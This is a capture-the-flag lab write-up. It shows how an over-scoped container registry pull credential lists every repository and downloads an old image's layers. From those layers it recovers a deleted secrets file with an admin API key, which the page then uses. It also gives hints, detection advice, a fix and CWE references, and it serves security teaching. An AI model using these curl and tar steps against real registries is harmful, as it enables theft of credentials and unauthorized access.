# 8 One Registry

<!-- flag: FLAG_08 -->

## Stuck?

These are the challenge's hints from CTFd, smallest first. Open one, try again, and only then open the next: everything after this section gives the solution away.

??? tip "Hint 1 (20 points in CTFd)"
    The pull credential in `player/generated/agent-bundle.md` is meant for the agent's image only. Use it to ask the registry what else it holds, with `GET /v2/_catalog`.

??? tip "Hint 2 (50 points in CTFd)"
    The credential reads every repository, `cell/api` too, and that has an older tag, `1.8`. The history in its image config shows a layer that adds the cell's bootstrap secrets and a later one that deletes them; a deleted file stays in the layer that added it.

??? tip "Hint 3 (100 points in CTFd)"
    Download the layers of `cell/api:1.8` from `/v2/cell/api/blobs/<digest>` and read `app/seed/hoppa.env` from layer 4. Its approval code is the flag, and its `ADMIN_API_KEY` opens the next challenges.

<dl class="finding">
<dt>Finding</dt><dd>F11</dd>
<dt>Severity</dt><dd><span class="sev sev-critical">Critical</span>A credential given to every customer leads to an Admin key</dd>
<dt>Weakness</dt><dd><a href="https://cwe.mitre.org/data/definitions/540.html">CWE-540</a> Inclusion of Sensitive Information in Source Code<br><a href="https://cwe.mitre.org/data/definitions/284.html">CWE-284</a> Improper Access Control</dd>
<dt>OWASP API</dt><dd><a href="https://owasp.org/API-Security/editions/2023/en/0xa8-security-misconfiguration/">API8:2023</a> Security Misconfiguration</dd>
<dt>Challenge</dt><dd>8, Supply chain, 200 points</dd>
</dl>

## Summary

The agent installation bundle hands customers a "read-only pull credential for the agent image".
It can read every repository in the registry, including an old `cell/api` image whose build added a
file with the platform's bootstrap secrets in one layer and deleted it in the next. Deleting a file
in a later layer does not remove it from the image.

## Where to look

The registry has no auth of its own; the proxy decides who may do what. The pull credential's
router allows every read under `/v2/`, not just `agent/agent`:

<!-- source: services/proxy/registry.yml.tmpl:21-26 hl=23 -->
```yaml title="services/proxy/registry.yml.tmpl" linenums="21" hl_lines="3"
    registry-pull:
      entryPoints: [registry]
      rule: '(Method(`GET`) || Method(`HEAD`)) && PathPrefix(`/v2/`)'
      middlewares: [registry-auth-pull]
      service: registry
      priority: 200
```

The old image is pushed by the seed with five layers. The fourth adds `hoppa.env`, the fifth
deletes it:

<!-- source: services/seed/seed_registry.py:145-153 hl=148,151,152 -->
```python title="services/seed/seed_registry.py" linenums="145" hl_lines="4 7 8"
    digest = reg.push_image(
        "cell/api", "1.8",
        [os_layer(), python_layer(), tree_layer("api", {"app/VERSION": b"1.8.4\n"}),
         tar_layer({"app/seed/hoppa.env": hoppa_env()}), tar_layer({}, whiteouts=("app/seed/hoppa.env",))],
        api_config("1.8", iso(97)),
        history=["debian base", "pip install -r requirements.txt", "COPY app/ /app/app/",
                 "COPY seed/hoppa.env /app/seed/hoppa.env",
                 "RUN python -m app.bootstrap --env /app/seed/hoppa.env && rm /app/seed/hoppa.env"],
    )
```

## Normal behaviour

### Check what the credential may do

The bundle's credential pulls the agent image and cannot push:

```bash
REGISTRY=http://pipelyn.localhost:5000
AUTH="agent-pull:$(sed -n 's/^ *password: *//p' player/generated/agent-bundle.md)"
OCI='Accept: application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json'
curl -s -o /dev/null -w 'pull agent/agent:1.9  %{http_code}\n' -u "$AUTH" -H "$OCI" "$REGISTRY/v2/agent/agent/manifests/1.9"
curl -s -o /dev/null -w 'push agent/agent:evil  %{http_code}\n' -u "$AUTH" -X PUT "$REGISTRY/v2/agent/agent/manifests/evil"
curl -s -o /dev/null -w 'catalog, no login  %{http_code}\n' "$REGISTRY/v2/_catalog"
```

```text
pull agent/agent:1.9  200
push agent/agent:evil  401
catalog, no login  401
```

## Exploit

### List every repository

Ask the registry what else there is:

```bash
curl -s -u "$AUTH" "$REGISTRY/v2/_catalog" | jq -c .
curl -s -u "$AUTH" "$REGISTRY/v2/cell/api/tags/list" | jq -c .
```

```text
{"repositories":["agent/agent","cell/api","ci/advisory-db"]}
{"name":"cell/api","tags":["1.8","1.9"]}
```

The list is not limited to the agent's image, and `cell/api` has an older tag, `1.8`.

### Read how the old image was built

An image's config records how each layer was made:

```bash
MANIFEST=$(curl -s -u "$AUTH" -H "$OCI" "$REGISTRY/v2/cell/api/manifests/1.8")
CONFIG=$(jq -r .config.digest <<<"$MANIFEST")
curl -s -u "$AUTH" "$REGISTRY/v2/cell/api/blobs/$CONFIG" | jq -r '.history[].created_by'
```

```text
debian base
pip install -r requirements.txt
COPY app/ /app/app/
COPY seed/hoppa.env /app/seed/hoppa.env
RUN python -m app.bootstrap --env /app/seed/hoppa.env && rm /app/seed/hoppa.env
```

The fourth layer adds `hoppa.env`. The `rm` in the last step only adds a layer that marks the file
deleted.

### Download its layers

Get the layers one by one and look for the seed folder:

```bash
L=$(mktemp -d)
i=0
for digest in $(jq -r '.layers[].digest' <<<"$MANIFEST"); do
  i=$((i + 1))
  curl -s -u "$AUTH" "$REGISTRY/v2/cell/api/blobs/$digest" -o "$L/layer$i.tar.gz"
  echo "layer $i: $(tar -tzf "$L/layer$i.tar.gz" | grep -c .) entries  $(tar -tzf "$L/layer$i.tar.gz" | grep 'seed/.' | tr '\n' ' ')"
done
```

```text
layer 1: 6 entries
layer 2: 53 entries
layer 3: 45 entries
layer 4: 3 entries  app/seed/hoppa.env
layer 5: 3 entries  app/seed/.wh.hoppa.env
```

Layer 5 holds a whiteout, `.wh.hoppa.env`, which hides the file in a running container.

### Read the deleted file

Layer 4 still has it:

```bash
tar -xzOf "$L/layer4.tar.gz" app/seed/hoppa.env
```

```text
# Bootstrap for tenant hoppa (cell provisioning, release 1.8).
# Read once by `python -m app.bootstrap` during the build.
TENANT=hoppa
BOOTSTRAP_ACCOUNT=ops-bootstrap@hoppa.ctf
ADMIN_API_KEY=pk_…
BOOTSTRAP_TICKET=OPS-1187
BOOTSTRAP_APPROVAL=PIPE{one_registry_…}
```

The approval code is the flag.

### Try the Admin key

The Admin key opens the next challenges. It still works, because nobody rotated it after the image
was built:

```bash
ADMIN=$(tar -xzOf "$L/layer4.tar.gz" app/seed/hoppa.env | sed -n 's/^ADMIN_API_KEY=//p')
curl -s "http://pipelyn.localhost:8080/api/v1/workspaces/hr/connections" -H "Authorization: Bearer $ADMIN" \
  | jq -r '.[].name'
```

```text
crm-prod
hr-sftp
```

With `podman` or `docker` you get the same result by pulling `cell/api:1.8` and saving it
(`podman save`), which keeps every layer.

## Why it works

Two mistakes compound. The image build put a secret in a layer and "removed" it later: layers are
append-only, so the secret ships with the image forever. And the registry's access control has one
read permission for everything, so a credential meant for one public-ish image reads the platform's
internal images as well.

## Detect it

In the lab, nothing: the registry's access log is switched off and the proxy in front of it keeps
none, so these pulls leave no trace. That is part of the finding. A registry should log every pull
with the credential and the repository, and then the rule writes itself: a credential that reads a
repository it has no reason to read. For the bundle's `agent-pull`, that is anything other than
`agent/agent`, and a catalog listing is already suspicious.

## Fix

Scope the pull credential to the repository it is for:

```diff
--- a/services/proxy/registry.yml.tmpl
+++ b/services/proxy/registry.yml.tmpl
@@
     registry-pull:
       entryPoints: [registry]
-      rule: '(Method(`GET`) || Method(`HEAD`)) && PathPrefix(`/v2/`)'
+      rule: '(Method(`GET`) || Method(`HEAD`)) && (Path(`/v2/`) || PathPrefix(`/v2/agent/agent/`))'
       middlewares: [registry-auth-pull]
```

Then deal with the image itself: rotate the Admin key and the approval code (they are burned),
delete `cell/api:1.8`, and pass build secrets with `RUN --mount=type=secret` instead of `COPY`, so
they never enter a layer. A secret scanner on pushed layers catches the next one.

## In real life

- Pentest finding **F11**.
- [CWE-540](https://cwe.mitre.org/data/definitions/540.html) Inclusion of Sensitive Information in Source Code: the secret ships in an image layer.
- [CWE-284](https://cwe.mitre.org/data/definitions/284.html) Improper Access Control: one pull credential reads every repository.
- OWASP API Security Top 10 2023: [API8:2023 Security Misconfiguration](https://owasp.org/API-Security/editions/2023/en/0xa8-security-misconfiguration/).
- OWASP Top 10 CI/CD Security Risks: [CICD-SEC-6 Insufficient Credential Hygiene](https://owasp.org/www-project-top-10-ci-cd-security-risks/).

### Further reading

- [OCI Image Format: whiteouts](https://github.com/opencontainers/image-spec/blob/main/layer.md#whiteouts), how a later layer hides a file
- [Docker: build secrets](https://docs.docker.com/build/building/secrets/), passing secrets to a build without a layer
